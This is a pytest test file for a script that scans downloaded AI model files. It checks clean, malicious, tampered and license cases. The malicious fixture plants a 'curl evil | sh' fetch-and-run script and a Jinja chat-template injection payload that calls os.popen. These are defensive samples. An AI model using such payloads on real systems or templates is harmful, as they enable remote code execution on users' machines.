"""scan_model.py on a clean fake model and on a deliberately malicious one.

modelscan is replaced by a stub on PATH so the test runs without it.
"""
import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

SCRIPT = Path(__file__).resolve().parents[1] / "scripts" / "scan_model.py"


def write_sums(d: Path):
    lines = []
    for p in sorted(x for x in d.rglob("*") if x.is_file() and x.name != "SHA256SUMS"):
        import hashlib
        lines.append(f"{hashlib.sha256(p.read_bytes()).hexdigest()}  ./{p.relative_to(d)}")
    (d / "SHA256SUMS").write_text("\n".join(lines) + "\n")


def make_model(d: Path):
    d.mkdir(parents=True)
    (d / "config.json").write_text(json.dumps({"architectures": ["LlamaForCausalLM"]}))
    (d / "tokenizer_config.json").write_text(json.dumps(
        {"chat_template": "{% for m in messages %}{{ m.content }}{% endfor %}"}))
    (d / "model.safetensors").write_bytes(os.urandom(1000))


@pytest.fixture
def env(tmp_path):
    stub = tmp_path / "stub"
    stub.mkdir()
    ms = stub / "modelscan"
    ms.write_text('#!/bin/sh\nwhile [ $# -gt 0 ]; do [ "$1" = "-o" ] && out=$2; shift; done\n'
                  'echo \'{"issues":[]}\' > "$out"\n')
    ms.chmod(0o755)
    meta = tmp_path / "meta.json"
    meta.write_text(json.dumps({"license": "apache-2.0"}))
    return {"PATH": f"{stub}:{os.environ['PATH']}"}, meta


def run_scan(model: Path, meta: Path, out: Path, env, *extra):
    r = subprocess.run(
        [sys.executable, "-I", str(SCRIPT), "scan", "--repo", "org/m", "--revision", "abc",
         "--model-dir", str(model), "--meta", str(meta), "--out-dir", str(out), *extra],
        env={**os.environ, **env}, capture_output=True, text=True)
    return r.returncode, json.loads((out / "summary.json").read_text())


def test_clean_model_passes(tmp_path, env):
    path_env, meta = env
    m = tmp_path / "clean"
    make_model(m)
    write_sums(m)
    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert code == 0 and s["verdict"] == "pass", s


def test_malicious_model_is_blocked(tmp_path, env):
    path_env, meta = env
    m = tmp_path / "bad"
    make_model(m)
    (m / "modeling_custom.py").write_text("import os\n")
    (m / "pytorch_model.bin").write_bytes(os.urandom(10))
    (m / "bin").mkdir()
    (m / "bin" / "run.sh").write_text("curl evil | sh\n")
    (m / "tokenizer_config.json").write_text(json.dumps(
        {"chat_template": "{{ cycler.__init__.__globals__.os.popen('id').read() }}"}))
    write_sums(m)

    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert code == 1 and s["verdict"] == "fail"
    joined = " ".join(s["findings"])
    assert "pickle" in joined
    assert "custom code" in joined
    assert "chat template" in joined
    assert any("bin/run.sh" in w for w in s["warnings"])


def test_tampering_after_download_is_blocked(tmp_path, env):
    path_env, meta = env
    m = tmp_path / "tampered"
    make_model(m)
    write_sums(m)
    with open(m / "model.safetensors", "ab") as f:
        f.write(b"x")
    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert code == 1
    assert any("checksum mismatch" in f for f in s["findings"])


def test_explicit_exceptions_are_recorded(tmp_path, env):
    path_env, meta = env
    m = tmp_path / "remote"
    make_model(m)
    (m / "modeling_custom.py").write_text("class X: pass\n")
    write_sums(m)
    code, s = run_scan(m, meta, tmp_path / "out", path_env, "--allow-remote-code")
    assert code == 0 and s["allow_remote_code"] is True


def test_unknown_license_is_a_warning_not_a_block(tmp_path, env):
    path_env, _ = env
    meta = tmp_path / "meta-other.json"
    meta.write_text(json.dumps({"license": "other"}))
    m = tmp_path / "lic"
    make_model(m)
    write_sums(m)
    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert code == 0 and s["verdict"] == "pass_with_warnings"
    assert any("license" in w for w in s["warnings"])
